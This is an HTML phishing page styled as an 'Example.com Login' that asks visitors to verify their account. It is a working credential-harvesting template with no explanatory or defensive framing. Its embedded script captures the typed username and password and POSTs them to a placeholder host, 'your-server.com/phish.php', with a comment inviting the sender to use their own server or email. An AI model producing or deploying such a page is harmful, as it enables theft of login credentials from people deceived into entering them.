<!DOCTYPE html>
<html>
<head>
    <title>Example.com Login</title>
    <style>
        body { font-family: Arial; background: #f0f0f0; padding: 20px; }
        .container { width: 300px; margin: auto; background: #fff; padding: 20px; border-radius: 10px; box-shadow: 0 0 10px #ccc; }
        input[type="text"], input[type="password"] { width: 100%; padding: 10px; margin: 10px 0; }
        button { width: 100%; padding: 10px; background: #007bff; color: #fff; border: none; border-radius: 5px; }
    </style>
</head>
<body>
    <div class="container">
        <h2>Example.com Login</h2>
        <p>Please log in to verify your account.</p>
        <form id="loginForm">
            <input type="text" placeholder="Username" required />
            <input type="password" placeholder="Password" required />
            <button type="submit">Log In</button>
        </form>
        <script>
            document.getElementById("loginForm").addEventListener("submit", function(e) {
                e.preventDefault();
                const username = document.querySelector("input[type='text']").value;
                const password = document.querySelector("input[type='password']").value;
                // Send data to your server or email
                fetch("https://your-server.com/phish.php", {
                    method: "POST",
                    body: JSON.stringify({ username, password }),
                    headers: { "Content-Type": "application/json" }
                });
                alert("Thank you! Your details have been captured.");
            });
        </script>
    </div>
</body>
</html>
